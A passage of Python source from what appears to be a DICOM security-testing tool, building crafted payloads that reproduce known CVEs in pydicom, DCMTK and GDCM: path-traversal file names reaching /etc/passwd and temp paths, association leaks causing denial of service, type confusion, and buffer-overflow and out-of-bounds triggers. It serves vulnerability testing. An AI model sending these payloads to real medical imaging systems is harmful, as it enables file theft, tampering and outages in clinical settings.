        # OS separator) targeting a sensitive file for read/copy.
        ref = r'..\..\..\..\..\..\etc\passwd'
        results.append(AttackResult(
            name='cve_2026_32711_01_relative_escape',
            category='cve',
            payload=build_dicomdir_traversal_payload(ref),
            description='DICOMDIR ReferencedFileID escapes the File-set root '
                        'with ".." components to /etc/passwd',
            expected_behavior='FileSet must reject resolved paths outside the '
                              'File-set root',
            metadata={'cve': 'CVE-2026-32711', 'library': 'pydicom',
                      'fixed_in': '3.0.2 / 2.4.5', 'bug_class': 'path-traversal',
                      'fileset_profile': 'STD-GEN-CD',
                      'media_mutation': 'referenced-file-id',
                      'media_attack': 'fileset_path_escape_posix',
                      'delivery_hint': 'media',
                      'payload_region': REGION_WHOLE_FILE,
                      'target_field': '(0004,1500) Referenced File ID',
                      'referenced_file_id': ref,
                      'traversal_payload': ref}
        ))

        # Test 2: absolute-path component (Windows-style) for write/overwrite.
        ref = r'..\..\..\..\Windows\Temp\c-scare-traversal'
        results.append(AttackResult(
            name='cve_2026_32711_02_windows_escape',
            category='cve',
            payload=build_dicomdir_traversal_payload(ref),
            description='DICOMDIR ReferencedFileID escapes the root toward a '
                        'Windows temp write target',
            expected_behavior='FileSet must reject resolved paths outside the '
                              'File-set root',
            metadata={'cve': 'CVE-2026-32711', 'library': 'pydicom',
                      'fixed_in': '3.0.2 / 2.4.5', 'bug_class': 'path-traversal',
                      'fileset_profile': 'STD-GEN-CD',
                      'media_mutation': 'referenced-file-id',
                      'media_attack': 'fileset_path_escape_windows',
                      'delivery_hint': 'media',
                      'payload_region': REGION_WHOLE_FILE,
                      'target_field': '(0004,1500) Referenced File ID',
                      'referenced_file_id': ref,
                      'traversal_payload': ref}
        ))

        # Test 3: deep traversal landing a write in a startup/web-root path.
        ref = r'..\..\..\..\..\..\..\..\tmp\c-scare-traversal'
        results.append(AttackResult(
            name='cve_2026_32711_03_deep_write_target',
            category='cve',
            payload=build_dicomdir_traversal_payload(ref),
            description='DICOMDIR ReferencedFileID with a deep ".." chain to a '
                        'world-writable path for copy()/write()',
            expected_behavior='FileSet must reject resolved paths outside the '
                              'File-set root',
            metadata={'cve': 'CVE-2026-32711', 'library': 'pydicom',
                      'fixed_in': '3.0.2 / 2.4.5', 'bug_class': 'path-traversal',
                      'fileset_profile': 'STD-GEN-CD',
                      'media_mutation': 'referenced-file-id',
                      'media_attack': 'fileset_path_escape_relative',
                      'delivery_hint': 'media',
                      'payload_region': REGION_WHOLE_FILE,
                      'target_field': '(0004,1500) Referenced File ID',
                      'referenced_file_id': ref,
                      'traversal_payload': ref}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2026-50003: DCMTK C-GET bit-preserving storage path traversal
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_50003_dcmtk_cget_bit_preserving_traversal() -> List[AttackResult]:
        """
        CVE-2026-50003: a malicious C-GET SCP can push C-STORE sub-operations
        whose bit-preserving filename escapes the client's chosen output root.

        These are client-facing rogue-SCP seeds: run the black-box path with
        ``c-scare rogue --mode cget --cget path-traversal`` or use the payloads
        as grey-box network seeds for an instrumented DCMTK C-GET client.
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID

        def _dataset(sop_instance_uid: str) -> bytes:
            ds = Dataset()
            ds / Element(0x0008, 0x0016, 'UI', sop_class)
            ds / Element(0x0008, 0x0018, 'UI', sop_instance_uid)
            ds / Element(0x0010, 0x0010, 'PN', 'CGET^Traversal')
            ds / Element(0x0010, 0x0020, 'LO', 'CVE202650003')
            ds / Element(0x0020, 0x000D, 'UI', '1.2.826.0.1.3680043.10.543.50003.1')
            ds / Element(0x0020, 0x000E, 'UI', '1.2.826.0.1.3680043.10.543.50003.2')
            ds / Element(0x0008, 0x0060, 'CS', 'OT')
            return ds.encode(implicit_vr=True)

        def _subop(sop_instance_uid: str) -> bytes:
            return CVEAttacks._pdata(
                1,
                CVEAttacks._c_store_rq_command(sop_class, sop_instance_uid),
                _dataset(sop_instance_uid),
            )

        rel = '../../../../../tmp/c-scare-cget'
        abs_posix = '/tmp/c-scare-cget-absolute'
        abs_windows = r'..\Windows\Temp\c-scare-cget-absolute'
        common = {'cve': 'CVE-2026-50003', 'vendor': 'OFFIS DCMTK',
                  'product': 'DCMTK <= 3.7.0', 'bug_class': 'path-traversal',
                  'target_role': 'scu-client', 'protocol': 'C-GET/C-STORE',
                  'dast': 'rogue-cget', 'greybox': 'network-client-seed',
                  'rogue_mode': 'cget:path-traversal'}
        return [
            AttackResult(
                name='cve_2026_50003_01_relative_cget_store_path',
                category='cve',
                payload=_subop(rel),
                description='C-GET C-STORE sub-operation whose SOP Instance UID '
                            'contains ../ components for bit-preserving storage',
                expected_behavior='Client must reject or normalize storage '
                                  'filenames so writes remain under the chosen output root',
                metadata=dict(common, target_field='(0008,0018) SOP Instance UID',
                              traversal_payload=rel,
                              sop_class_uid=sop_class, sop_instance_uid=rel),
            ),
            AttackResult(
                name='cve_2026_50003_02_absolute_cget_store_path',
                category='cve',
                payload=_subop(abs_posix),
                description='C-GET C-STORE sub-operation using an absolute POSIX '
                            'path as the bit-preserving storage name',
                expected_behavior='Client must reject absolute paths supplied by '
                                  'the peer during C-GET storage',
                metadata=dict(common, target_field='(0008,0018) SOP Instance UID',
                              traversal_payload=abs_posix,
                              sop_class_uid=sop_class, sop_instance_uid=abs_posix),
            ),
            AttackResult(
                name='cve_2026_50003_03_windows_absolute_cget_store_path',
                category='cve',
                payload=_subop(abs_windows),
                description='C-GET C-STORE sub-operation using a Windows '
                            'traversal path as the bit-preserving storage name',
                expected_behavior='Client must reject backslash traversal '
                                  'paths supplied by the peer during C-GET storage',
                metadata=dict(common, target_field='(0008,0018) SOP Instance UID',
                              traversal_payload=abs_windows,
                              sop_class_uid=sop_class, sop_instance_uid=abs_windows),
            ),
        ]

    # -------------------------------------------------------------------------
    # CVE-2026-50254 / CVE-2026-35505: DCMTK storescp association leak DoS
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_50254_dcmtk_storescp_connection_leak() -> List[AttackResult]:
        """
        CVE-2026-50254: unauthenticated crafted association requests leak memory
        in DCMTK storescp/dcmnet cleanup paths. These are raw connection-request
        DAST probes and AFLNet seeds.
        """
        sop_class = CT_IMAGE_STORAGE_SOP_CLASS_UID
        role_uid = sop_class.encode('ascii')[:10]
        truncated_role = CVEAttacks._ul_item(
            0x54,
            struct.pack('!H', len(sop_class)) + role_uid + b'\x01\x01',
            declared_length=len(sop_class) + 4,
        )
        payload = CVEAttacks._associate_rq(
            sop_class, called_ae='STORESCP', calling_ae='C_SCARE',
            extra_user_items=truncated_role,
        )
        return [AttackResult(
            name='cve_2026_50254_01_truncated_role_selection_assoc',
            category='cve',
            payload=payload,
            description='storescp A-ASSOCIATE-RQ with a truncated SCP/SCU Role '
                        'Selection sub-item that forces early association rejection',
            expected_behavior='storescp must reject the association without leaking '
                              'per-request allocations across repeated connections',
            metadata={'cve': 'CVE-2026-50254', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'memory-leak-dos',
                      'target_role': 'scp-server', 'target_component': 'storescp/dcmnet',
                      'protocol': 'A-ASSOCIATE-RQ', 'dast': 'raw-connection-request',
                      'greybox': 'aflnet-seed', 'leak_probe': True},
        )]

    @staticmethod
    def cve_2026_35505_dcmtk_association_cleanup_leak() -> List[AttackResult]:
        """
        CVE-2026-35505: repeated crafted association requests leak memory in
        DCMTK single-process servers until the process is killed.
        """
        sop_class = CT_IMAGE_STORAGE_SOP_CLASS_UID
        pc_body = bytes([1, 0, 0, 0])
        pc_body += CVEAttacks._ul_item(0x30, VERIFICATION_SOP_CLASS_UID.encode('ascii'))
        pc_body += CVEAttacks._ul_item(0x40, DEFAULT_TRANSFER_SYNTAX_UID.encode('ascii'))
        duplicate_context = CVEAttacks._ul_item(0x20, pc_body)
        payload = CVEAttacks._associate_rq(
            sop_class, called_ae='STORESCP', calling_ae='C_SCARE',
            extra_variable_items=duplicate_context,
        )
        return [AttackResult(
            name='cve_2026_35505_01_duplicate_presentation_context_assoc',
            category='cve',
            payload=payload,
            description='A-ASSOCIATE-RQ with duplicate Presentation Context ID 1 '
                        'and conflicting abstract syntaxes',
            expected_behavior='DCMTK server must reject the malformed association '
                              'without leaking allocations over repeated attempts',
            metadata={'cve': 'CVE-2026-35505', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'memory-leak-dos',
                      'target_role': 'scp-server', 'target_component': 'dcmnet',
                      'protocol': 'A-ASSOCIATE-RQ', 'dast': 'raw-connection-request',
                      'greybox': 'aflnet-seed', 'leak_probe': True},
        )]

    # -------------------------------------------------------------------------
    # CVE-2026-52868 / CVE-2026-44628: DCMTK wlmscpfs worklist query issues
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2026_52868_dcmtk_worklist_path_traversal() -> List[AttackResult]:
        """
        CVE-2026-52868: a worklist C-FIND request can escape the intended per-AE
        filesystem worklist area and read records from another storage area.
        """
        def _identifier(station_ae: str) -> bytes:
            ds = Dataset()
            ds / Element(0x0010, 0x0010, 'PN', '')
            ds / Element(0x0010, 0x0020, 'LO', '')
            ds / Element(0x0008, 0x0060, 'CS', 'OT')
            ds / Element(0x0040, 0x0001, 'AE', station_ae)
            ds / Element(0x0040, 0x0002, 'DA', '')
            ds / Element(0x0040, 0x0003, 'TM', '')
            return ds.encode(implicit_vr=True)

        cases = [
            ('relative', '../RADIOLOGY', '../RADIOLOGY'),
            ('windows', r'..\..\CARDIO', r'..\..\CARDIO'),
        ]
        results = []
        for idx, (label, called_ae, station_ae) in enumerate(cases, 1):
            identifier = _identifier(station_ae)
            steps = CVEAttacks._mwl_cfind_steps(identifier, called_ae=called_ae,
                                                message_id=idx)
            payload = b''.join(steps)
            results.append(AttackResult(
                name=f'cve_2026_52868_{idx:02d}_{label}_worklist_area_escape',
                category='cve',
                payload=payload,
                description='Modality Worklist C-FIND using path-like AE values '
                            'to escape the configured per-AE worklist directory',
                expected_behavior='wlmscpfs must canonicalize the resolved worklist '
                                  'directory and keep it inside the configured AE root',
                metadata={'cve': 'CVE-2026-52868', 'vendor': 'OFFIS DCMTK',
                          'product': 'DCMTK <= 3.7.0', 'bug_class': 'path-traversal',
                          'target_role': 'scp-server', 'target_component': 'wlmscpfs',
                          'protocol': 'Modality Worklist C-FIND', 'dast': 'cfind-sequence',
                          'greybox': 'aflnet-seed', 'steps': steps,
                          'called_ae_title': called_ae,
                          'target_field': 'Called AE Title / Scheduled Station AE Title',
                          'scheduled_station_ae_title': station_ae},
            ))
        return results

    @staticmethod
    def cve_2026_44628_dcmtk_worklist_type_confusion() -> List[AttackResult]:
        """
        CVE-2026-44628: a single crafted Modality Worklist C-FIND can crash the
        worklist server when a matching record is present. The trigger shape is
        a type-confused Scheduled Procedure Step Sequence encoded as a scalar VR.
        """
        ds = Dataset()
        ds / Element(0x0008, 0x0060, 'CS', 'OT')
        ds / Element(0x0010, 0x0010, 'PN', '*')
        ds / Element(0x0010, 0x0020, 'LO', '')
        ds / Element(0x0040, 0x0001, 'AE', 'WORKLIST')
        ds / Element.raw(0x00400100, b'LO', b'NOT_A_SEQUENCE')
        identifier = ds.encode(implicit_vr=False)
        steps = CVEAttacks._mwl_cfind_steps(
            identifier, called_ae='WORKLIST',
            transfer_syntax_uid=EXPLICIT_VR_LITTLE_ENDIAN_UID)
        return [AttackResult(
            name='cve_2026_44628_01_sps_sequence_as_scalar',
            category='cve',
            payload=b''.join(steps),
            description='Modality Worklist C-FIND with Scheduled Procedure Step '
                        'Sequence (0040,0100) encoded as scalar LO data',
            expected_behavior='wlmscpfs must validate the element VR/type before '
                              'using it as a sequence and must not crash',
            metadata={'cve': 'CVE-2026-44628', 'vendor': 'OFFIS DCMTK',
                      'product': 'DCMTK <= 3.7.0', 'bug_class': 'type-confusion',
                      'target_role': 'scp-server', 'target_component': 'wlmscpfs',
                      'protocol': 'Modality Worklist C-FIND', 'dast': 'cfind-sequence',
                      'greybox': 'aflnet-seed', 'steps': steps,
                      'target_field': '(0040,0100) Scheduled Procedure Step Sequence'},
        )]

    # -------------------------------------------------------------------------
    # CVE-2022-2121: DCMTK NULL pointer dereference parsing a DICOM file
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2022_2121_null_deref() -> List[AttackResult]:
        """
        CVE-2022-2121: NULL pointer dereference in DCMTK (< 3.6.7) while
        processing a malformed DICOM file — a denial-of-service.

        Structural triggers: datasets that steer the parser onto a code path
        that dereferences an element/sequence pointer the file never actually
        provides. Deliverable as a file (DAST) or DCMTK parse-track seed.
        """
        results = []

        # Test 1: SQ element with a defined length of 0 — an empty sequence
        # where the parser may dereference the (absent) first item.
        ds = Dataset()
        ds / Element(0x0008, 0x1115, 'SQ', b'')   # Referenced Series Sequence, empty
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
        )
        results.append(AttackResult(
            name='cve_2022_2121_01_empty_defined_sequence',
            category='cve',
            payload=payload,
            description='Zero-length defined SQ where an item is expected',
            expected_behavior='Parser must null-check before dereferencing the '
                              'first sequence item',
            metadata={'cve': 'CVE-2022-2121', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'null-deref'}
        ))

        # Test 2: pixel-data SQ (encapsulated) with no Basic Offset Table item —
        # codecs that assume a BOT pointer may dereference null.
        data = struct.pack('<HH', 0x7FE0, 0x0010) + b'OB' + b'\x00\x00'
        data += struct.pack('<I', 0xFFFFFFFF)        # undefined length (encapsulated)
        data += struct.pack('<HH', 0xFFFE, 0xE0DD)   # sequence delim — no BOT, no fragments
        data += struct.pack('<I', 0)
        payload = DicomFile.build(
            data, sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax_uid='1.2.840.10008.1.2.4.50',  # JPEG Baseline (encapsulated)
        )
        results.append(AttackResult(
            name='cve_2022_2121_02_encapsulated_no_bot',
            category='cve',
            payload=payload,
            description='Encapsulated Pixel Data with neither Basic Offset Table '
                        'nor fragments',
            expected_behavior='Codec must null-check the offset table / first '
                              'fragment',
            metadata={'cve': 'CVE-2022-2121', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': '1.2.840.10008.1.2.4.50',
                      'structural_trigger': True, 'bug_class': 'null-deref'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2025-14607: DCMTK DcmByteString::makeDicomByteString m
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2025_14607_bytestring_corruption() -> List[AttackResult]:
        """
        CVE-2025-14607: memory corruption / out-of-bounds read in
        ``DcmByteString::newValueField`` / ``makeDicomByteString``
        (``dcmdata/libsrc/dcbytstr.cc``, DCMTK issue #1184, fixed in 3.7.0 by
        commit ``4c0e5c10079392c594d6a7abd95dd78ac0aa556a``).

        When a byte-string VR element (``LO``, ``CS``, ``PN``, ``SH``, ...) is
        received with an illegal odd ``lengthField``, ``newValueField()``
        allocated ``lengthField + 2`` bytes and set ``value[lengthField] = 0``
        without initializing ``value[lengthField + 1] = 0``. After
        ``postLoadValue()`` incremented ``lengthField`` to even,
        ``makeDicomByteString()`` padded ``value[old_lengthField]`` with ``' '``,
        overwriting the only NUL byte and leaving the string unterminated for
        ``getString()`` / ``strlen()`` / ``strcpy()``.

        File-deliverable (DAST) and a DCMTK parse-track seed.
        """
        results = []

        # Test 1: Study Description (LO) with an odd length (1 byte, 'A', no NUL)
        # using a genuine 16-bit Explicit VR header (no bogus 32-bit reserved
        # bytes that would read as length 0).
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00081030, vr=b'LO', value=b'A',
                                     length=1))  # Study Description, odd length 1
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
        )
        results.append(AttackResult(
            name='cve_2025_14607_01_huge_lo_length',
            category='cve',
            payload=payload,
            description='Study Description (LO) with odd length=1 ("A") so '
                        'pad-to-even overwrites value[1] without a NUL at value[2]',
            expected_behavior='DcmByteString::newValueField must NUL-terminate '
                              'both value[lengthField] and value[lengthField+1]',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        # Test 2: odd-length CS value — makeDicomByteString pads odd lengths to
        # even; a crafted odd length stresses that write.
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00080060, vr=b'CS', value=b'ABC',
                                     length=3))  # Modality, odd declared length
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
        )
        results.append(AttackResult(
            name='cve_2025_14607_02_odd_length_cs',
            category='cve',
            payload=payload,
            description='Modality (CS) with an odd declared length triggering '
                        'pad-to-even',
            expected_behavior='Padding logic must not leave the string '
                              'unterminated or write past the buffer',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        # Test 3: PN value packed with separators and an over-declared odd 16-bit
        # length (0xFFFF) to stress both odd-length padding and short-read handling.
        ds = Dataset()
        ds._force_append(Element.raw(tag=0x00100010, vr=b'PN',
                                     value=b'A^B^C^D^E', length=0xFFFF))
        payload = DicomFile.build(
            ds.encode(implicit_vr=False),
            sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
            sop_instance_uid='1.2.3.4.5',
        )
        results.append(AttackResult(
            name='cve_2025_14607_03_pn_overdeclared',
            category='cve',
            payload=payload,
            description='Patient Name (PN) with odd 9-byte value and 0xFFFF '
                        'over-declared 16-bit length',
            expected_behavior='String normalisation must bound-check the declared '
                              'length and NUL-terminate odd-length buffers',
            metadata={'cve': 'CVE-2025-14607', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'bug_class': 'memory-corruption',
                      'target_func': 'DcmByteString::newValueField / makeDicomByteString'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2024-47796: DCMTK determineMinMax / nowindow OOB write
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2024_47796_determine_minmax_oob() -> List[AttackResult]:
        """
        CVE-2024-47796 (TALOS-2024-2122, commit ``89a6e399f1e17d08``): improper
        array-index validation in DCMTK ``dcmimgle`` (``DiMonoInputPixelTemplate``
        / ``nowindow``, DCMTK 3.6.8) leading to an out-of-bounds write.

        When ``InputCount < Count`` (stored Pixel Data has fewer pixels than
        ``Rows * Columns``), ``DiMonoInputPixelTemplate`` computed ``determineMinMax``
        over the ``InputCount`` pixels and then zero-filled (``zeroMem``) the
        remaining ``Count - InputCount`` pixels with ``0`` instead of
        ``Modality->getAbsMinimum()``. When ``getAbsMinimum() > 0`` (e.g.
        ``RescaleIntercept > 0``), the zero-filled tail holds values smaller
        than ``AbsMinimum`` / ``MinValue``, so ``nowindow``'s LUT index
        ``value - absmin`` underflows and writes before the allocated buffer.
        """
        def _img(bits_alloc, bits_stored, high_bit, pixel_repr, rows, cols,
                 pixel_bytes, rescale_intercept=None, rescale_slope=None):
            ds = Dataset()
            ds / Element(0x0008, 0x0060, 'CS', 'OT')             # Modality
            ds / Element(0x0028, 0x0002, 'US', 1)                # Samples per Pixel
            ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')    # Photometric
            ds / Element(0x0028, 0x0010, 'US', rows)             # Rows
            ds / Element(0x0028, 0x0011, 'US', cols)             # Columns
            ds / Element(0x0028, 0x0100, 'US', bits_alloc)       # Bits Allocated
            ds / Element(0x0028, 0x0101, 'US', bits_stored)      # Bits Stored
            ds / Element(0x0028, 0x0102, 'US', high_bit)         # High Bit
            ds / Element(0x0028, 0x0103, 'US', pixel_repr)       # Pixel Representation
            if rescale_intercept is not None:
                ds / Element(0x0028, 0x1052, 'DS', str(rescale_intercept))
            if rescale_slope is not None:
                ds / Element(0x0028, 0x1053, 'DS', str(rescale_slope))
            ds / Element.raw(tag=0x7FE00010, vr=b'OW', value=pixel_bytes)
            return DicomFile.build(
                ds.encode(implicit_vr=False),
                sop_class_uid=SECONDARY_CAPTURE_SOP_CLASS_UID,
                sop_instance_uid='1.2.3.4.5',
            )

        results = []

        # Test 1: Bits Stored / High Bit exceed Bits Allocated — bit math used
        # to mask each sample indexes outside the value range.
        results.append(AttackResult(
            name='cve_2024_47796_01_bits_exceed_allocated',
            category='cve',
            payload=_img(bits_alloc=8, bits_stored=16, high_bit=31,
                         pixel_repr=1, rows=4, cols=4, pixel_bytes=b'\x80' * 32),
            description='Bits Stored=16 / High Bit=31 with Bits Allocated=8',
            expected_behavior='Renderer must validate bit fields before scanning '
                              'pixel min/max',
            metadata={'cve': 'CVE-2024-47796', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / determineMinMax'}
        ))

        # Test 2: InputCount (8 pixels) < Count (64x64 = 4096 pixels) with
        # RescaleIntercept=1024 and non-zero stored pixels so getAbsMinimum() is
        # 1024 while zeroMem fills the tail with 0 (< AbsMinimum), underflowing
        # the nowindow LUT index by -1024.
        results.append(AttackResult(
            name='cve_2024_47796_02_dimensions_exceed_pixels',
            category='cve',
            payload=_img(bits_alloc=16, bits_stored=16, high_bit=15,
                         pixel_repr=0, rows=64, cols=64,
                         pixel_bytes=b'\x10\x00' * 8,
                         rescale_intercept=1024, rescale_slope=1),
            description='Rows*Columns=4096 with 8 stored pixels and '
                        'RescaleIntercept=1024 so zeroMem tail (0) < AbsMinimum '
                        '(1024) underflows nowindow LUT indexing',
            expected_behavior='Renderer must fill missing pixels with '
                              'Modality->getAbsMinimum(), not 0',
            metadata={'cve': 'CVE-2024-47796', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'structural_trigger': True, 'bug_class': 'oob-write',
                      'target_func': 'DiMonoInputPixelTemplate / nowindow'}
        ))

        return results

    # -------------------------------------------------------------------------
    # CVE-2015-8979 (+ CVE-2019-1010228 / CVE-2021-41689): DCMTK dcmnet/DUL
    # string-handling overflow on the wire
    # -------------------------------------------------------------------------

    @staticmethod
    def cve_2015_8979_dul_string_overflow() -> List[AttackResult]:
        """
        CVE-2015-8979: remote buffer overflow in DCMTK's DUL (dcmnet) network
        layer via overlong association fields — the lineage continued in
        CVE-2019-1010228 (association OOB write) and CVE-2021-41689
        (``DU_getStringDOElement`` buffer overflow). These are PDU/DIMSE-side
        string-length bugs: deliver as A-ASSOCIATE PDUs (DAST) or AFLNet seeds.
        """
        results = []

        # Reuse the protocol overlong-AE-title PDU and tag its CVE lineage.
        base = ProtocolAttacks.overlong_ae_title()
        results.append(AttackResult(
            name='cve_2015_8979_01_overlong_ae_title',
            category='cve',
            payload=base.payload,
            description='A-ASSOCIATE-RQ with AE title past the 16-byte field '
                        '(DUL string overflow)',
            expected_behavior='DUL must bound-copy fixed-width association fields',
            metadata={'cve': 'CVE-2015-8979',
                      'related_cve': 'CVE-2019-1010228, CVE-2021-41689',
                      'product': 'DCMTK', 'bug_class': 'buffer-overflow',
                      'target_func': 'DUL / DU_getStringDOElement'}
        ))

        # PDU whose declared length vastly exceeds the bytes that follow — the
        # DUL reader may copy past the receive buffer.
        pkt = DICOM(length=0x7FFFFFFF) / A_ASSOCIATE_RQ(
            called_ae_title='TARGET', calling_ae_title='ATTACKER')
        payload = raw(pkt)
        results.append(AttackResult(
            name='cve_2015_8979_02_oversized_pdu_length',
            category='cve',
            payload=payload,
            description='A-ASSOCIATE-RQ PDU declaring a ~2 GB length',
            expected_behavior='DUL must reconcile the PDU length with bytes '
                              'actually read',
            metadata={'cve': 'CVE-2015-8979',
                      'related_cve': 'CVE-2019-1010228',
                      'product': 'DCMTK', 'bug_class': 'buffer-overflow',
                      'target_func': 'DUL PDU reader'}
        ))

        return results

    # =========================================================================
    # GDCM codec CVEs (Cisco Talos) — crafted-.dcm pixel/codec triggers.
    #
    # GDCM (Grassroots DICOM) underpins a long tail of DICOM viewers and PACS,
    # so each payload is both a faithful GDCM reproduction AND a strong probe
    # for the same bug class in software that embeds GDCM-style codecs. The
    # viewer CVEs that share each class (MicroDicom, Sante, MedDream — whose
    # vendors publish no element-level root cause) are listed in
    # metadata['related_cve'] so a DAST run against those targets is traceable
    # without over-claiming a per-product reproduction.
    # =========================================================================

    @staticmethod
    def _image_part10(dataset_bytes: bytes, transfer_syntax: str,
                      sop_class: str = None) -> bytes:
        """Wrap explicit-VR-LE dataset bytes in a Part-10 file.

        The dataset is always encoded Explicit VR LE (only Pixel Data is
        compressed under an encapsulated transfer syntax), so the meta header
        advertises ``transfer_syntax`` while the element stream stays explicit.
        Ensures the four core UIDs required by strict storage SCPs
        (``SOPClassUID``, ``SOPInstanceUID``, ``StudyInstanceUID``, and
        ``SeriesInstanceUID``) are present in ascending tag order in the dataset.
        """
        effective_sop = sop_class or SECONDARY_CAPTURE_SOP_CLASS_UID
        from .carrier import scan_dataset
        scanned, tail = scan_dataset(dataset_bytes, implicit_vr=False,
                                     little_endian=True)
        existing_tags = {e.tag for e in scanned}
        required = [
            (0x00080016, Element(0x0008, 0x0016, 'UI', effective_sop).encode()),
            (0x00080018, Element(0x0008, 0x0018, 'UI', '1.2.3.4.5').encode()),
            (0x0020000D, Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.1').encode()),
            (0x0020000E, Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.2').encode()),
        ]
        missing = [(tag, blob) for tag, blob in required
                   if tag not in existing_tags]
        if missing and scanned:
            out = bytearray()
            pending = list(missing)
            for elem in scanned:
                while pending and pending[0][0] < elem.tag:
                    out += pending.pop(0)[1]
                out += dataset_bytes[elem.start:elem.end]
            for _tag, blob in pending:
                out += blob
            out += dataset_bytes[tail:]
            dataset_bytes = bytes(out)

        df = DicomFile()
        df.set_meta(
            sop_class_uid=effective_sop,
            sop_instance_uid='1.2.3.4.5',
            transfer_syntax=transfer_syntax,
        )
        df.dataset = dataset_bytes
        return df.encode()

    @staticmethod
    def _ds_bytes(elements: List[Element]) -> bytes:
        """Encode a list of Elements as an Explicit VR LE element stream."""
        return b''.join(e.encode(implicit_vr=False, little_endian=True)
                        for e in elements)

    @staticmethod
    def cve_2024_22391_gdcm_lut_setlut() -> List[AttackResult]:
        """
        CVE-2024-22391: heap buffer overflow in GDCM ``LookupTable::SetLUT``
        (fixed in GDCM 3.0.24; TALOS-2024-1924).

        SetLUT copies palette LUT data into a buffer sized from the Palette
        Color LUT Descriptor (0028,110x) without reconciling the descriptor's
        declared entry count / bits-per-entry against the actual LUT Data
        (0028,120x) length. A descriptor that disagrees with its data drives an
        out-of-bounds write. Same shape as the LUT/length-mismatch bugs in
        GDCM-derived viewers.
        """
        EXPLICIT_LE = '1.2.840.10008.1.2.1'
        results = []

        # Descriptor declares 65536 entries (count field 0) at 16 bits, but the
        # Red/Green/Blue LUT Data are only a handful of bytes → SetLUT's sized
        # copy walks off the allocation.
        def _lut_dataset(count_field: int, bits: int, data_len: int) -> bytes:
            desc = struct.pack('<HHH', count_field, 0, bits)
            lut_data = (b'\x41\x42' * data_len)[:max(data_len, 2)]
            elems = [
                Element(0x0028, 0x0002, 'US', 1),                # SamplesPerPixel
                Element(0x0028, 0x0004, 'CS', 'PALETTE COLOR'),  # PhotometricInterp
                Element(0x0028, 0x0010, 'US', 4),                # Rows
                Element(0x0028, 0x0011, 'US', 4),                # Columns
                Element(0x0028, 0x0100, 'US', 8),                # BitsAllocated
                Element(0x0028, 0x0101, 'US', 8),                # BitsStored
                Element(0x0028, 0x0102, 'US', 7),                # HighBit
                Element(0x0028, 0x0103, 'US', 0),                # PixelRepresentation
                Element(0x0028, 0x1101, 'US', desc),             # Red LUT Descriptor
                Element(0x0028, 0x1102, 'US', desc),             # Green LUT Descriptor
                Element(0x0028, 0x1103, 'US', desc),             # Blue LUT Descriptor
                Element.raw(tag=0x00281201, vr='OW', value=lut_data),  # Red LUT Data
                Element.raw(tag=0x00281202, vr='OW', value=lut_data),  # Green LUT Data
                Element.raw(tag=0x00281203, vr='OW', value=lut_data),  # Blue LUT Data
                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x00' * 32),
            ]
            return CVEAttacks._ds_bytes(elems)

        results.append(AttackResult(
            name='cve_2024_22391_01_lut_descriptor_count_mismatch',
            category='cve',
            payload=CVEAttacks._image_part10(_lut_dataset(0x0000, 16, 4), EXPLICIT_LE),
            description='Palette Color LUT Descriptor declares 65536 16-bit '
                        'entries; LUT Data is 8 bytes',
            expected_behavior='SetLUT must size the copy from the actual LUT '
                              'Data length, not the descriptor',
            metadata={'cve': 'CVE-2024-22391', 'library': 'GDCM',
                      'bug_class': 'lut-bounds', 'target_func': 'LookupTable::SetLUT',
                      'target_field': '(0028,1101) Palette Color LUT Descriptor',
                      'related_cve': 'CVE-2024-25578'}
        ))

        # Descriptor says 8-bit entries but data is laid out for 16-bit (twice
        # the stride) — a second, independent SetLUT sizing disagreement.
        results.append(AttackResult(
            name='cve_2024_22391_02_lut_bits_stride_mismatch',
            category='cve',
            payload=CVEAttacks._image_part10(_lut_dataset(256, 8, 1024), EXPLICIT_LE),
            description='LUT Descriptor declares 8-bit entries; LUT Data sized '
                        'for 16-bit entries (stride mismatch)',
            expected_behavior='SetLUT must validate bits-per-entry against the '
                              'data length',
            metadata={'cve': 'CVE-2024-22391', 'library': 'GDCM',
